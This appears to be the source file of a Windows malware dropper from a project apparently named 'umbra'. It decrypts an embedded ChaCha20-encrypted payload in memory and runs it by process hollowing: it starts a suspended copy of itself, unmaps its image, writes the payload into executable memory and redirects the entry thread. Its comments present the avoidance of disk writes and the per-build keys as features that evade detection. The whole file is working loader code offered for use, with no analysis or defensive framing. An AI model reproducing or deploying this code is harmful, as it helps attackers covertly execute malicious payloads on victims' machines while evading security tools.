#include <windows.h>
#include "payload.h"
#include "../stub/umbra_crypto.h"

// In-memory payload execution:
//
//   1. the payload is ChaCha20-decrypted into a memory-mapped view (never a
//      file: there is no %TEMP% drop and no fixed seed - the key and nonce are
//      generated per build by tools/make_payload.py);
//   2. a suspended copy of this process is created and its image is replaced
//      with the payload before the loader runs, so LdrInitializeThunk
//      initializes the payload (imports, relocations, TLS, exception tables)
//      as the process image;
//   3. the thread entry is redirected to the payload entry point and the
//      process is resumed; its exit code is the payload's exit code.
//
// This dropper is freestanding (entry: dropper_entry, no CRT startup).

static unsigned char *g_payload;

typedef LONG (NTAPI *tNtQueryInformationProcess)(HANDLE, ULONG, PVOID, ULONG,
                                                 PULONG);
typedef LONG (NTAPI *tNtUnmapViewOfSection)(HANDLE, PVOID);

typedef struct {
    PVOID Reserved1;
    PVOID PebBaseAddress;
    PVOID Reserved2[2];
    ULONG_PTR UniqueProcessId;
    PVOID Reserved3;
} PBI;

static void zero_mem(void *dst, unsigned size)
{
    volatile unsigned char *p = (volatile unsigned char *)dst;
    for (unsigned i = 0; i < size; i++)
        p[i] = 0;
}

static int load_payload()
{
    HANDLE mapping = CreateFileMappingA(INVALID_HANDLE_VALUE, NULL,
                                        PAGE_READWRITE, 0, PAYLOAD_LEN, NULL);
    if (!mapping)
        return 0;
    g_payload = (unsigned char *)MapViewOfFile(mapping, FILE_MAP_ALL_ACCESS,
                                              0, 0, PAYLOAD_LEN);
    CloseHandle(mapping);
    if (!g_payload)
        return 0;
    volatile unsigned char *dst = g_payload;
    for (unsigned i = 0; i < PAYLOAD_LEN; i++)
        dst[i] = PAYLOAD[i];
    ucrypto::chacha20_xor(g_payload, PAYLOAD_LEN, PAYLOAD_KEY, PAYLOAD_NONCE, 0);
    return 1;
}

static int run_payload()
{
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)g_payload;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return 10;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(g_payload + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return 10;
#ifdef _WIN64
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64)
        return 10;
#else
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_I386)
        return 10;
#endif
    if (nt->OptionalHeader.SizeOfHeaders > PAYLOAD_LEN)
        return 10;

    char self[MAX_PATH];
    if (!GetModuleFileNameA(NULL, self, MAX_PATH))
        return 11;
    char command[MAX_PATH + 4];
    unsigned n = 0;
    command[n++] = '"';
    for (unsigned i = 0; self[i] && n < MAX_PATH + 1; i++)
        command[n++] = self[i];
    command[n++] = '"';
    command[n] = 0;

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    zero_mem(&si, sizeof(si));
    si.cb = sizeof(si);
    zero_mem(&pi, sizeof(pi));
    if (!CreateProcessA(NULL, command, NULL, NULL, FALSE, CREATE_SUSPENDED,
                        NULL, NULL, &si, &pi))
        return 11;

    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    tNtQueryInformationProcess query = (tNtQueryInformationProcess)
        GetProcAddress(ntdll, "NtQueryInformationProcess");
    tNtUnmapViewOfSection unmap = (tNtUnmapViewOfSection)
        GetProcAddress(ntdll, "NtUnmapViewOfSection");
    if (!query || !unmap) {
        TerminateProcess(pi.hProcess, 12);
        return 12;
    }

    PBI pbi;
    zero_mem(&pbi, sizeof(pbi));
    if (query(pi.hProcess, 0, &pbi, sizeof(pbi), NULL) != 0) {
        TerminateProcess(pi.hProcess, 12);
        return 12;
    }
    ULONG_PTR host_base = 0;
    SIZE_T peb_off = sizeof(void *) == 8 ? 0x10 : 0x08;
    if (!ReadProcessMemory(pi.hProcess, (unsigned char *)pbi.PebBaseAddress +
                           peb_off, &host_base, sizeof(host_base), NULL)) {
        TerminateProcess(pi.hProcess, 12);
        return 12;
    }

    // Replace the suspended process image before its loader runs.
    unmap(pi.hProcess, (PVOID)host_base);
    ULONG_PTR target = (ULONG_PTR)VirtualAllocEx(
        pi.hProcess, (PVOID)host_base, nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!target)
        target = (ULONG_PTR)VirtualAllocEx(
            pi.hProcess, NULL, nt->OptionalHeader.SizeOfImage,
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!target) {
        TerminateProcess(pi.hProcess, 13);
        return 13;
    }
    WriteProcessMemory(pi.hProcess, (unsigned char *)pbi.PebBaseAddress +
                       peb_off, &target, sizeof(target), NULL);

    unsigned char *raw = (unsigned char *)VirtualAlloc(
        NULL, nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!raw) {
        TerminateProcess(pi.hProcess, 14);
        return 14;
    }
    for (unsigned i = 0; i < nt->OptionalHeader.SizeOfHeaders; i++)
        raw[i] = g_payload[i];
    IMAGE_SECTION_HEADER *section = IMAGE_FIRST_SECTION(nt);
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (!section[i].SizeOfRawData)
            continue;
        if (section[i].PointerToRawData + section[i].SizeOfRawData > PAYLOAD_LEN) {
            VirtualFree(raw, 0, MEM_RELEASE);
            TerminateProcess(pi.hProcess, 14);
            return 14;
        }
        for (DWORD j = 0; j < section[i].SizeOfRawData; j++)
            raw[section[i].VirtualAddress + j] =
                g_payload[section[i].PointerToRawData + j];
    }
    BOOL wrote = WriteProcessMemory(pi.hProcess, (PVOID)target, raw,
                                    nt->OptionalHeader.SizeOfImage, NULL);
    VirtualFree(raw, 0, MEM_RELEASE);
    if (!wrote) {
        TerminateProcess(pi.hProcess, 14);
        return 14;
    }

    CONTEXT ctx;
    zero_mem(&ctx, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) {
        TerminateProcess(pi.hProcess, 15);
        return 15;
    }
#ifdef _WIN64
    ctx.Rcx = (DWORD64)(target + nt->OptionalHeader.AddressOfEntryPoint);
#else
    ctx.Eax = (DWORD)(target + nt->OptionalHeader.AddressOfEntryPoint);
#endif
    if (!SetThreadContext(pi.hThread, &ctx)) {
        TerminateProcess(pi.hProcess, 15);
        return 15;
    }
    ResumeThread(pi.hThread);
    WaitForSingleObject(pi.hProcess, INFINITE);
    DWORD code = 16;
    GetExitCodeProcess(pi.hProcess, &code);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return (int)code;
}

extern "C" void dropper_entry()
{
    ExitProcess((UINT)(load_payload() ? run_payload() : 17));
}
